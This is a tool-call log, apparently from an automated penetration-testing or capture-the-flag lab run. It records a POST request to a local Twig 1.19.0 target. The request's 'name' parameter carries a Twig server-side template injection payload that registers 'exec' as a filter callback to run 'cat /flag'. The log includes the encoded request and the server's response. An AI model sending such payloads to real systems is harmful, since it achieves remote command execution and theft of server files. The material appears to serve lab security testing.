# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Identifier**: twig_ssti_single_quote_cve2016
- **Call ID**: 3Kkz2MBMYEMMmSe7F4y0BtrnpAa

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: POST
post-params: name={{_self.env.registerUndefinedFilterCallback('exec')}}{{_self.env.getFilter('cat /flag')}}
redirect-times: 0
show-request: "no"
timeout: 10
url: http://127.0.0.1:8080/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:8080/)
[info] request packet (368 bytes):
POST / HTTP/1.1
Host: 127.0.0.1:8080
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Length: 128
Content-Type: application/x-www-form-urlencoded

name=%7B%7B_self.env.registerUndefinedFilterCallback%28%27exec%27%29%7D%7D%7B%7B_self.env.getFilter%28%27cat+%2Fflag%27%29%7D%7D
[info] remote 127.0.0.1:8080 is open
[info] dns: 91ns, connect: 267.797µs, server: 32.602523ms, total: 33.733034ms
[info] response: HTTP/1.1 200 OK (body size: 173)
[info] response packet [size:371] saved to /home/djx/yakit-projects/temp/http-response-1047174676.txt
[info] response packet (371 bytes):
HTTP/1.1 200 OK
Date: Thu, 10 Dec 2026 02:02:25 GMT
Server: Apache/2.4.54 (Debian)
X-Powered-By: PHP/7.4.33
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 173

<strong> is in stock! Come back and test another one. </strong><br/>Twig version: 1.19.0<br/>Loaded extension: core, escaper, optimizer<br/><br/><a href="index.php">Back</a>
``````````

## STDERR

(empty)
